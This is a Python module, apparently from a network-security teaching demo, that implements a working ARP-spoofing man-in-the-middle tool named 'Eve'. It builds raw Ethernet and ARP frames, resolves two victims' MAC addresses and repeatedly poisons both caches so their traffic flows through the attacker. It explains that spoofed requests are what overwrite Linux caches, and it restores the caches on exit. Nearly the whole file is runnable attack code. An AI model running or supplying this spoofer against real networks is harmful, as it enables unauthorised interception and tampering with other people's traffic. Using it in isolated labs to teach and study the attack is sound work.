"""Eve's ARP spoofer, built from raw frames with the standard library only.

No scapy: Eve opens one ``AF_PACKET`` raw socket and writes the Ethernet frame
and the 28-byte ARP payload byte by byte, so every field is visible in the
demo. She:

1. learns each target's real MAC with a who-has request (``resolve``);
2. every ``interval`` seconds tells each target that the *other* target's IP is
   at Eve's MAC, so both victims send their traffic to Eve (``poison_round``);
3. on Ctrl-C / SIGTERM, re-ARPs with the correct MACs so both caches heal.

Why a spoofed *request* and not only a reply: a Linux target ignores an
unsolicited ARP reply for an address it already has cached, but it will
create or overwrite a neighbour entry for the sender of an ARP *request*.
Eve therefore sends both an op=2 reply and an op=1 request each round; the
request is the one that actually moves a Linux cache. (Verified on this kernel;
see scripts/netns_smoke.sh for the topology.)
"""

import signal
import socket
import struct
import sys
import time
from collections.abc import Callable

ETH_P_ARP = 0x0806
ETH_HTYPE = 1  # hardware type: Ethernet
ETH_PTYPE = 0x0800  # protocol type: IPv4
ARP_REQUEST = 1
ARP_REPLY = 2
BROADCAST = b"\xff\xff\xff\xff\xff\xff"
ZERO_MAC = b"\x00\x00\x00\x00\x00\x00"
UNSPEC_IP = "0.0.0.0"  # sender IP of a who-has probe: no own IP needed

ETH_HEADER_LEN = 14
ARP_PAYLOAD_LEN = 28
ARP_FRAME_LEN = ETH_HEADER_LEN + ARP_PAYLOAD_LEN

_RED = "\033[1;31m"
_DIM = "\033[2m"
_RESET = "\033[0m"


class SpooferError(Exception):
    """Something the spoofer cannot recover from: no privilege, no reply."""


def mac_to_bytes(mac: str) -> bytes:
    """``"02:00:00:00:00:03"`` -> the 6 raw bytes."""
    return bytes.fromhex(mac.replace(":", ""))


def mac_to_str(raw: bytes) -> str:
    """The 6 raw bytes -> ``"02:00:00:00:00:03"``."""
    return ":".join(f"{b:02x}" for b in raw)


def iface_mac(iface: str) -> bytes:
    """Read ``iface``'s own MAC from ``/sys/class/net/<iface>/address``."""
    try:
        with open(f"/sys/class/net/{iface}/address") as handle:
            return mac_to_bytes(handle.read().strip())
    except OSError as error:
        raise SpooferError(f"cannot read MAC of {iface}: {error}") from None


def build_arp_payload(
    op: int,
    sender_mac: bytes,
    sender_ip: str,
    target_mac: bytes,
    target_ip: str,
) -> bytes:
    """The 28-byte ARP payload, one named field at a time."""
    htype = struct.pack("!H", ETH_HTYPE)  # hardware type: Ethernet
    ptype = struct.pack("!H", ETH_PTYPE)  # protocol type: IPv4
    hlen = struct.pack("!B", 6)  # hardware (MAC) address length
    plen = struct.pack("!B", 4)  # protocol (IPv4) address length
    oper = struct.pack("!H", op)  # 1 = request, 2 = reply
    sha = sender_mac  # sender hardware address
    spa = socket.inet_aton(sender_ip)  # sender protocol address
    tha = target_mac  # target hardware address
    tpa = socket.inet_aton(target_ip)  # target protocol address
    return htype + ptype + hlen + plen + oper + sha + spa + tha + tpa


def build_arp_frame(
    eth_dst: bytes,
    eth_src: bytes,
    op: int,
    sender_mac: bytes,
    sender_ip: str,
    target_mac: bytes,
    target_ip: str,
) -> bytes:
    """A full Ethernet frame: 14-byte header + the ARP payload."""
    ethertype = struct.pack("!H", ETH_P_ARP)
    eth_header = eth_dst + eth_src + ethertype  # dst MAC, src MAC, ethertype
    payload = build_arp_payload(op, sender_mac, sender_ip, target_mac, target_ip)
    return eth_header + payload


def parse_arp(frame: bytes) -> tuple[int, bytes, str, bytes, str]:
    """Parse ``(op, sender_mac, sender_ip, target_mac, target_ip)`` from a frame.

    ``frame`` includes the 14-byte Ethernet header. Raises ``ValueError`` if it
    is too short or is not an ARP frame.
    """
    if len(frame) < ARP_FRAME_LEN:
        raise ValueError(f"frame too short for ARP: {len(frame)} bytes")
    (ethertype,) = struct.unpack_from("!H", frame, 12)
    if ethertype != ETH_P_ARP:
        raise ValueError(f"not an ARP frame: ethertype {ethertype:#06x}")
    arp = frame[ETH_HEADER_LEN:ARP_FRAME_LEN]
    (op,) = struct.unpack_from("!H", arp, 6)
    sender_mac = arp[8:14]
    sender_ip = socket.inet_ntoa(arp[14:18])
    target_mac = arp[18:24]
    target_ip = socket.inet_ntoa(arp[24:28])
    return op, sender_mac, sender_ip, target_mac, target_ip


def open_socket(iface: str) -> socket.socket:
    """Open an ``AF_PACKET`` raw socket bound to ``iface`` for ARP frames."""
    try:
        sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(ETH_P_ARP))
    except PermissionError:
        raise SpooferError(
            "need root or CAP_NET_RAW to open a raw (AF_PACKET) socket"
        ) from None
    sock.bind((iface, 0))
    return sock


def resolve(
    sock: socket.socket, own_mac: bytes, target_ip: str, timeout: float
) -> bytes:
    """Return ``target_ip``'s MAC via a who-has request; raise on no answer.

    The request carries sender IP ``0.0.0.0`` (an ARP probe), so Eve needs no
    IP of her own. The target still replies to Eve's MAC.
    """
    request = build_arp_frame(
        BROADCAST, own_mac, ARP_REQUEST, own_mac, UNSPEC_IP, ZERO_MAC, target_ip
    )
    sock.send(request)
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        sock.settimeout(max(0.0, deadline - time.monotonic()))
        try:
            frame = sock.recv(2048)
        except TimeoutError:
            break
        try:
            op, sender_mac, sender_ip, _, _ = parse_arp(frame)
        except ValueError:
            continue
        if op == ARP_REPLY and sender_ip == target_ip:
            return sender_mac
    raise SpooferError(f"{target_ip} did not answer ARP within {timeout:g}s")


def _tell(
    sock: socket.socket,
    victim_mac: bytes,
    victim_ip: str,
    claimed_ip: str,
    claimed_mac: bytes,
) -> None:
    """Tell ``victim`` that ``claimed_ip`` is at ``claimed_mac``.

    Sends both an op=2 reply and an op=1 request unicast to the victim's MAC;
    on Linux the request is what actually updates the cache.
    """
    reply = build_arp_frame(
        victim_mac,
        claimed_mac,
        ARP_REPLY,
        claimed_mac,
        claimed_ip,
        victim_mac,
        victim_ip,
    )
    request = build_arp_frame(
        victim_mac,
        claimed_mac,
        ARP_REQUEST,
        claimed_mac,
        claimed_ip,
        ZERO_MAC,
        victim_ip,
    )
    sock.send(reply)
    sock.send(request)


class Reporter:
    """Prints poison rounds in Eve's style: red for what she tells whom."""

    def __init__(self, write: Callable[[str], None], color: bool) -> None:
        self.write = write
        self.color = color

    def info(self, text: str) -> None:
        self.write(f"eve: {text}")

    def act(self, text: str) -> None:
        self.write(f"{_RED}eve: {text}{_RESET}" if self.color else f"eve: {text}")


class Spoofer:
    """Keeps two targets poisoned so Eve sits between them, and heals on exit."""

    def __init__(
        self,
        sock: socket.socket,
        own_mac: bytes,
        targets: list[tuple[str, bytes]],
        reporter: Reporter,
    ) -> None:
        self.sock = sock
        self.own_mac = own_mac
        self.targets = targets  # [(ip, real_mac), (ip, real_mac)]
        self.reporter = reporter
        self.stop = False

    def poison_round(self) -> None:
        """Tell each target the other target's IP is at Eve's MAC."""
        (ip_a, mac_a), (ip_b, mac_b) = self.targets
        _tell(self.sock, mac_a, ip_a, ip_b, self.own_mac)
        _tell(self.sock, mac_b, ip_b, ip_a, self.own_mac)
        eve = mac_to_str(self.own_mac)
        self.reporter.act(f"told {ip_a} that {ip_b} is at {eve}")
        self.reporter.act(f"told {ip_b} that {ip_a} is at {eve}")

    def restore(self) -> None:
        """Re-ARP both targets with the correct MACs, several times."""
        (ip_a, mac_a), (ip_b, mac_b) = self.targets
        for _ in range(5):
            _tell(self.sock, mac_a, ip_a, ip_b, mac_b)
            _tell(self.sock, mac_b, ip_b, ip_a, mac_a)
            time.sleep(0.1)
        self.reporter.info(
            f"restored: {ip_a} -> {mac_to_str(mac_a)}, {ip_b} -> {mac_to_str(mac_b)}"
        )

    def run(self, interval: float) -> None:
        """Poison every ``interval`` seconds until stopped, then heal."""
        self._install_signals()
        self.reporter.info(
            f"poisoning {self.targets[0][0]} <-> {self.targets[1][0]} "
            f"every {interval:g}s (Ctrl-C to stop and restore)"
        )
        while not self.stop:
            self.poison_round()
            # Sleep in short steps so a signal is acted on promptly.
            slept = 0.0
            while slept < interval and not self.stop:
                time.sleep(min(0.1, interval - slept))
                slept += 0.1
        self.restore()

    def _install_signals(self) -> None:
        def handler(_signum: int, _frame: object) -> None:
            self.stop = True

        signal.signal(signal.SIGINT, handler)
        signal.signal(signal.SIGTERM, handler)


def spoof(
    iface: str,
    target_ips: list[str],
    interval: float,
    write: Callable[[str], None],
    color: bool,
    resolve_timeout: float = 2.0,
) -> None:
    """Resolve both targets, then poison them until a signal arrives."""
    if len(target_ips) != 2:
        raise SpooferError("spoof needs exactly two --target addresses")
    reporter = Reporter(write, color)
    own_mac = iface_mac(iface)
    reporter.info(f"on {iface}, own MAC {mac_to_str(own_mac)}")
    sock = open_socket(iface)
    try:
        targets = []
        for ip in target_ips:
            mac = resolve(sock, own_mac, ip, resolve_timeout)
            reporter.info(f"resolved {ip} -> {mac_to_str(mac)}")
            targets.append((ip, mac))
        Spoofer(sock, own_mac, targets, reporter).run(interval)
    finally:
        sock.close()


def main(iface: str, target_ips: list[str], interval: float, color: bool) -> int:
    """CLI helper: run the spoofer, mapping ``SpooferError`` to a clean exit."""
    try:
        spoof(iface, target_ips, interval, lambda line: print(line, flush=True), color)
    except SpooferError as error:
        print(f"spoof: error: {error}", file=sys.stderr, flush=True)
        return 1
    return 0
